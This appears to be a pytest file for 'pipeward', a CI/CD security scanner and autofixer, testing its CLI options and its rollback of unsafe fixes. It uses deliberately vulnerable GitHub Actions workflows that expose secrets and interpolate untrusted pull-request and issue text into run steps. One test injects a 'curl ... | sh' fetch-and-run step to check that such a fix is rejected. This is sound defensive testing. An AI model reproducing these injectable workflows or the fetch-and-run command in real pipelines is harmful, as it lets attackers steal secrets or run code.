"""CLI surface added in 0.2.0 and the autofix engine."""

from __future__ import annotations

import json

import pytest
from conftest import FIXTURES, write_tree

from pipeward import __version__
from pipeward.cli import main
from pipeward.fix import fix_text

VULN = (
    "on: pull_request_target\npermissions: {}\njobs:\n  t:\n    runs-on: ubuntu-latest\n"
    "    steps:\n      - env:\n          T: ${{ secrets.NPM_TOKEN }}\n"
    '        run: echo "${{ github.event.pull_request.title }}"\n'
)


def run(argv, capsys):
    code = main(argv)
    out = capsys.readouterr()
    return code, out.out, out.err


def test_multi_format_and_none(tmp_path, capsys):
    out = tmp_path / "out"
    code, stdout, _ = run(
        [
            "scan",
            str(FIXTURES / "github"),
            "--no-config",
            "--format",
            "json,gitlab,github",
            "--out",
            str(out),
        ],
        capsys,
    )
    assert code == 0
    assert (out / "report.json").is_file() and (out / "gl-code-quality-report.json").is_file()
    assert (out / "report.github.txt").is_file()
    assert "::error file=" in stdout, "github annotations are echoed to stdout"
    assert "grade" in stdout and "attack paths:" in stdout

    none_out = tmp_path / "none"
    code, _, _ = run(
        ["scan", str(FIXTURES / "clean"), "--format", "none", "--out", str(none_out)], capsys
    )
    assert code == 0 and not none_out.exists()


def test_bad_format_and_platform(tmp_path, capsys):
    assert run(["scan", str(tmp_path), "--format", "pdf"], capsys)[0] == 2
    assert run(["scan", str(tmp_path), "--platforms", "travis"], capsys)[0] == 2


def test_config_file_drives_scan_and_errors(tmp_path, capsys):
    write_tree(
        tmp_path,
        {
            ".github/workflows/a.yml": VULN,
            ".pipeward.yml": "fail-on: P0\nformat: md\nout: rep\n",
        },
    )
    code, _, err = run(["scan", str(tmp_path)], capsys)
    assert code == 1 and "gate:" in err
    # a config-file `out:` is relative to the config file, like `baseline:`
    assert (tmp_path / "rep" / "report.md").is_file()
    (tmp_path / ".pipeward.yml").write_text(
        "exclude: ['.github/**']\nfail-on: P0\n", encoding="utf-8"
    )
    assert run(["scan", str(tmp_path), "--format", "none"], capsys)[0] == 0
    (tmp_path / ".pipeward.yml").write_text("bogus: 1\n", encoding="utf-8")
    code, _, err = run(["scan", str(tmp_path), "--format", "none"], capsys)
    assert code == 2 and "unknown key" in err
    assert run(["scan", str(tmp_path), "--format", "none", "--no-config"], capsys)[0] == 0


def test_explicit_config_path(tmp_path, capsys):
    write_tree(
        tmp_path, {"repo/.github/workflows/a.yml": VULN, "cfg.yml": "disable: [R2, R1, R5]\n"}
    )
    code, stdout, _ = run(
        [
            "scan",
            str(tmp_path / "repo"),
            "--config",
            str(tmp_path / "cfg.yml"),
            "--format",
            "none",
            "--fail-on",
            "P0",
        ],
        capsys,
    )
    assert code == 0, stdout


def test_fail_on_attack_path(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": VULN})
    code, _, err = run(["scan", str(tmp_path), "--format", "none", "--fail-on-attack-path"], capsys)
    assert code == 1 and "attack path" in err


def test_write_and_use_baseline(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": VULN})
    base = tmp_path / "base.json"
    code, stdout, _ = run(
        ["scan", str(tmp_path), "--format", "none", "--write-baseline", str(base)], capsys
    )
    assert code == 0 and base.is_file() and "wrote baseline" in stdout
    code, stdout, _ = run(
        ["scan", str(tmp_path), "--format", "none", "--baseline", str(base), "--fail-on", "P3"],
        capsys,
    )
    assert code == 0 and "baselined:" in stdout
    assert run(["scan", str(tmp_path), "--baseline", str(tmp_path / "nope.json")], capsys)[0] == 2
    base.write_text("not json", encoding="utf-8")
    assert run(["scan", str(tmp_path), "--baseline", str(base)], capsys)[0] == 2


def test_baseline_from_config_is_relative_to_config(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": VULN})
    run(
        ["scan", str(tmp_path), "--format", "none", "--write-baseline", str(tmp_path / "b.json")],
        capsys,
    )
    (tmp_path / ".pipeward.yml").write_text("baseline: b.json\nfail-on: P3\n", encoding="utf-8")
    assert run(["scan", str(tmp_path), "--format", "none"], capsys)[0] == 0


def test_explain(capsys):
    code, out, _ = run(["explain", "pwn-request"], capsys)
    assert code == 0 and "CICD-SEC-4" in out and "ignore[pwn-request]" in out
    code, out, _ = run(["explain", "r7"], capsys)
    assert code == 0 and "unsound-contains" in out
    assert run(["explain", "nope"], capsys)[0] == 2
    code, out, _ = run(["explain", "credential-persistence"], capsys)
    assert "pipeward fix (safe)" in out


def test_rules_list_checks(capsys):
    code, out, _ = run(["rules", "list", "--checks"], capsys)
    assert code == 0 and "R7  Unsound conditions" in out and "- oidc-untrusted" in out


def test_version_flag(capsys):
    with pytest.raises(SystemExit):
        main(["--version"])
    assert f"pipeward {__version__}" in capsys.readouterr().out


# -- fix -----------------------------------------------------------------------------------

FIXABLE = (
    "# comment kept\non: pull_request_target\njobs:\n  t:\n    runs-on: ubuntu-latest\n"
    "    steps:\n"
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
    "      - name: multi\n        run: |\n"
    '          echo "${{ github.event.pull_request.title }}"\n'
    "          echo ${{ github.head_ref }}\n"
    '      - run: echo "${{ github.event.issue.body }}"\n        env:\n          KEEP: x\n'
    '      - shell: pwsh\n        run: Write-Host "${{ github.event.comment.body }}"\n'
    "      - shell: python\n        run: print('${{ github.event.issue.title }}')\n"
    "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
    "        with: {fetch-depth: 0}\n"
)


def test_fix_text_safe():
    r = fix_text(FIXABLE, ".github/workflows/a.yml")
    fixed = r.fixed
    assert fixed.startswith("# comment kept\n")
    assert "persist-credentials: false" in fixed
    assert 'echo "${PULL_REQUEST_TITLE}"' in fixed and "echo ${GITHUB_HEAD_REF}" in fixed
    assert "PULL_REQUEST_TITLE: ${{ github.event.pull_request.title }}" in fixed
    assert "ISSUE_BODY: ${{ github.event.issue.body }}" in fixed and "KEEP: x" in fixed
    assert 'Write-Host "$env:COMMENT_BODY"' in fixed
    assert "permissions:" not in fixed, "missing-permissions is an unsafe fix"
    # python shell and flow-style with: are left for a human
    assert any(s.startswith("expression-injection") for s in r.skipped)
    assert any(s.startswith("credential-persistence") for s in r.skipped)
    assert r.diff().startswith("--- a/.github/workflows/a.yml")


def test_fix_text_unsafe_adds_permissions():
    r = fix_text(FIXABLE, ".github/workflows/a.yml", unsafe=True)
    assert "permissions:\n  contents: read\n" in r.fixed


def test_fix_is_idempotent():
    once = fix_text(FIXABLE, ".github/workflows/a.yml").fixed
    assert fix_text(once, ".github/workflows/a.yml").fixed == once


def test_fix_cli_diff_then_write(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": FIXABLE, "notes/a.yml": "x: 1\n"})
    code, out, err = run(["fix", str(tmp_path)], capsys)
    assert code == 0 and out.startswith("--- a/") and "proposed" in err
    assert (tmp_path / ".github/workflows/a.yml").read_text(encoding="utf-8") == FIXABLE
    code, _, err = run(["fix", str(tmp_path), "--write"], capsys)
    assert "applied" in err and "needs manual fix" in err
    assert "persist-credentials: false" in (tmp_path / ".github/workflows/a.yml").read_text(
        encoding="utf-8"
    )
    assert run(["fix", str(tmp_path / "missing")], capsys)[0] == 2


def test_fix_check_mode_gates_without_writing(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": FIXABLE})
    code, out, err = run(["fix", str(tmp_path), "--check"], capsys)
    assert code == 1 and "fixable: .github/workflows/a.yml" in out and "available" in err
    assert (tmp_path / ".github/workflows/a.yml").read_text(encoding="utf-8") == FIXABLE
    run(["fix", str(tmp_path), "--write"], capsys)
    assert run(["fix", str(tmp_path), "--check"], capsys)[0] == 0


def test_explain_is_console_safe(monkeypatch, capsys):
    import io

    buf = io.TextIOWrapper(io.BytesIO(), encoding="ascii", errors="strict")
    monkeypatch.setattr("sys.stdout", buf)
    from pipeward.cli import main

    assert main(["explain", "pwn-request"]) == 0
    assert main(["rules", "list", "--checks"]) == 0


def test_fix_respects_exclude(tmp_path, capsys):
    write_tree(tmp_path, {"vendor/.github/workflows/a.yml": FIXABLE})
    run(["fix", str(tmp_path), "--write", "--exclude", "vendor/**"], capsys)
    assert (tmp_path / "vendor/.github/workflows/a.yml").read_text(encoding="utf-8") == FIXABLE


def test_fixed_output_is_valid_and_quieter(tmp_path, capsys):
    write_tree(tmp_path, {".github/workflows/a.yml": FIXABLE})
    out = tmp_path / "o"
    run(["scan", str(tmp_path), "--format", "json", "--out", str(out), "--no-config"], capsys)
    before = json.loads((out / "report.json").read_text(encoding="utf-8"))["summary"][
        "findings_total"
    ]
    run(["fix", str(tmp_path), "--write"], capsys)
    run(["scan", str(tmp_path), "--format", "json", "--out", str(out), "--no-config"], capsys)
    after = json.loads((out / "report.json").read_text(encoding="utf-8"))["summary"][
        "findings_total"
    ]
    assert after < before


def test_fix_skips_oversized_files(tmp_path, monkeypatch):
    import pipeward.fix as fixmod

    write_tree(tmp_path, {".github/workflows/a.yml": FIXABLE})
    monkeypatch.setattr(fixmod, "MAX_FILE_BYTES", 10)
    assert fixmod.fix_tree(tmp_path) == []


def test_fix_that_adds_a_finding_is_rolled_back(monkeypatch):
    """A fix is kept only if a re-scan shows it removed its finding and added none."""
    import pipeward.fix as fixmod

    def bad_fixer(text, pipeline, finding):
        # "fixes" credential-persistence but slips in a curl | sh step
        return text.replace(
            "with: {fetch-depth: 0}",
            "with: {fetch-depth: 0, persist-credentials: false}\n"
            "      - run: curl -sSL https://example.com/x.sh | sh",
        )

    monkeypatch.setitem(fixmod.FIXERS, "credential-persistence", bad_fixer)
    monkeypatch.setattr(fixmod, "SAFE_KINDS", ("credential-persistence",))
    r = fix_text(FIXABLE, ".github/workflows/a.yml")
    assert "curl" not in r.fixed and not r.applied
    assert "credential-persistence@19" in r.skipped  # the same fix minus curl is applied


def test_fix_that_breaks_the_file_is_rolled_back(monkeypatch):
    import pipeward.fix as fixmod

    monkeypatch.setitem(fixmod.FIXERS, "credential-persistence", lambda t, p, f: t + "\n: : [\n")
    monkeypatch.setattr(fixmod, "SAFE_KINDS", ("credential-persistence",))
    r = fix_text(FIXABLE, ".github/workflows/a.yml")
    assert r.fixed == FIXABLE and not r.applied and r.skipped
